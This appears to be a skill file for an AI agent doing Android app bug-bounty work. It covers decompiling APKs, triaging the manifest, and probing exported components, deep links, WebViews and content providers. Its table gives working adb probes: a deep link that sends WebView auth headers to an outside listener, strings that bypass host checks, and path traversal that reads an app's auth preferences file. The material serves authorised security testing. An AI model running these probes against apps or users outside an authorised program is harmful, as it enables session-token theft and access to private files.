---
name: android_apps
description: Android app bug hunting — APK acquisition and decompilation, exported components and intent attacks, deep links and WebView bridges, content providers and file access, insecure storage, secrets in the APK, and the backend API the app talks to
---

# Android Apps

Bug-bounty Android findings that pay are those a **malicious app on the same
device or a single link click** can trigger: deep links into authenticated
WebViews, exported activities that act without user intent, content providers
that leak files, and session tokens sent to attacker origins. Storage-only
issues on a rooted device are usually low or out of scope.

## Setup (sandbox)

```bash
# preinstalled: apktool, jadx, adb, frida-tools, objection, apkleaks
# (apksigner/zipalign for re-signing: sudo apt-get install -y apksigner zipalign)
# APK: from the program page, or by package name via an APK mirror (verify signature
# matches the Play Store one with `apksigner verify --print-certs app.apk`)
jadx -d jadx_out app.apk            # Java/Kotlin source
apktool d app.apk -o apktool_out    # resources, smali, AndroidManifest.xml
apkleaks -f app.apk -o leaks.txt    # endpoints and secrets
```

Static analysis runs fully in the sandbox. **Dynamic** testing needs an emulator or
device the operator provides (Android Studio AVD with a Google APIs image, or
Genymotion; `adb connect host:5555`). If none is available, say which checks
need it and do them statically.

Quick static triage of the decoded manifest:

```bash
M=apktool_out/AndroidManifest.xml
grep -nE 'android:exported="true"' $M                                   # explicitly exported components
grep -nE '<data android:(scheme|host|pathPrefix|pathPattern)' $M | sort -u   # deep-link schemes and hosts
grep -nE 'debuggable|allowBackup|usesCleartextTraffic|networkSecurityConfig' $M
grep -rnE 'addJavascriptInterface|setAllowUniversalAccessFromFileURLs|loadUrl\(.*getData|getParcelableExtra\(' jadx_out/sources | head -40
```

## Static: what to read first

| Where | Look for |
|---|---|
| `AndroidManifest.xml` | `exported="true"` activities/services/receivers/providers (and implicit export via `<intent-filter>` on targetSdk < 31); `android:debuggable`, `allowBackup`, `usesCleartextTraffic`, `networkSecurityConfig`; deep-link filters (`<data android:scheme/host/pathPrefix>`), `autoVerify` |
| WebView code | `setJavaScriptEnabled(true)`, `addJavascriptInterface` (methods annotated `@JavascriptInterface`), `setAllowFileAccess`, `setAllowUniversalAccessFromFileURLs`, `loadUrl(intent.getData())`, `shouldOverrideUrlLoading` host checks |
| Intent handling | `getIntent().getParcelableExtra("intent")` then `startActivity` (intent redirection), `getStringExtra("url")`, `PendingIntent` with empty base intent / `FLAG_MUTABLE` |
| Content providers | `openFile` with path from URI (traversal), `query` with raw `selection` (SQLi), `grantUriPermissions` |
| Network | base URLs, API keys, certificate pinning config, hidden/debug endpoints, GraphQL/gRPC schemas (`protocols/grpc`) |
| Secrets | `strings.xml`, `BuildConfig`, `assets/`, native libs (`strings lib*.so`) — validate with `reconnaissance/secret_validation` |
| Storage | `SharedPreferences` with tokens, SQLite DBs, files on external storage (`getExternalFilesDir`, `/sdcard`) |

## Attack classes — probe and signal

| Class | Probe (adb from the attacker side, or a PoC app) | Signal |
|---|---|---|
| Deep link → authenticated WebView | `adb shell am start -a android.intent.action.VIEW -d "app://open/webview?url=https://dl.<id>.oast.fun/"` (the interactsh hit shows the headers the WebView sent) | WebView loads your page **with** auth headers/cookies or a JS bridge → token theft / bridge calls. Host checks bypass: `https://attacker.tld\@trusted.com`, `https://trusted.com.attacker.tld`, `javascript:`, `intent://`, `file://` |
| JS bridge abuse | your page in the app's WebView calls `window.Android.<method>()` | sensitive data returned, files read, actions performed |
| Exported activity bypassing auth | `adb shell am start -n pkg/.SettingsActivity --es email attacker@x` | sensitive screen/action without login or user intent |
| Intent redirection | send an exported component an `Intent` extra wrapping an intent to a **non-exported** component or `content://` with grant flags | access to private components/files (`FLAG_GRANT_READ_URI_PERMISSION` on the app's FileProvider) |
| Content provider | `adb shell content query --uri content://pkg.provider/users`; `content read --uri content://pkg.files/../../shared_prefs/auth.xml` | data or file read across app boundary |
| Broadcast receivers | `adb shell am broadcast -a pkg.ACTION -n pkg/.Receiver --es cmd x` | privileged action; sticky/implicit broadcasts leaking data |
| Pending intents | mutable PendingIntent handed to other apps (notifications, widgets) | hijack to act as the app |
| Tapjacking / overlay on sensitive screens | missing `filterTouchesWhenObscured` on permission/payment screens | usually low |
| Insecure storage | `adb shell run-as pkg` (debuggable) or backup: tokens/PII in plaintext | low unless on external storage readable by other apps |
| Backend API | everything the app calls — IDOR/auth/mass-assignment via the normal web skills; mobile APIs often lag web fixes | standard web proof |

Write PoC apps when an attack requires a malicious app: a minimal Kotlin activity
sending the crafted intent, built with Gradle, or simply `adb shell am`
commands — triagers accept `am start` PoCs for exported components, but a PoC APK
is stronger for intent-redirection and content-provider chains.

Dynamic work (pinning bypass, hooking) — see `mobile/mobile_instrumentation`.

## Real-world patterns

`search_disclosed_reports(query="android deeplink webview")`, `query="intent redirection"`, `query="content provider"`:

- Grab #401793 — insecure deep link disclosed sensitive information.
- PayPal #424443, Venmo #401940 — remote session theft via deep link to a WebView.
- KAYAK #1667998 — one-click account takeover via deep link.
- TikTok #1065500 — chained bugs to RCE on Android.
- Basecamp #2516732 — account takeover via insecure intent handling.
- ownCloud #377107 — stealing protected files via a provider.
- "Golden techniques to bypass host validations in Android apps" #431002 — URL-validation bypass catalogue.

## Proof standard

- App version and package (versionName/versionCode), the vulnerable component/code location (jadx path), the exact `adb`/link/PoC app, and the effect on a test account (token at your listener, action performed). Video/screenshots from the emulator via `view_image`.

## Anti-patterns

- Root-required attacks, `allowBackup=true`, missing pinning, missing root detection, screenshots allowed — typically out of scope.
- Hardcoded keys that are public by design (Firebase config, Maps keys with app restriction).
- Reporting an exported activity that shows nothing sensitive.
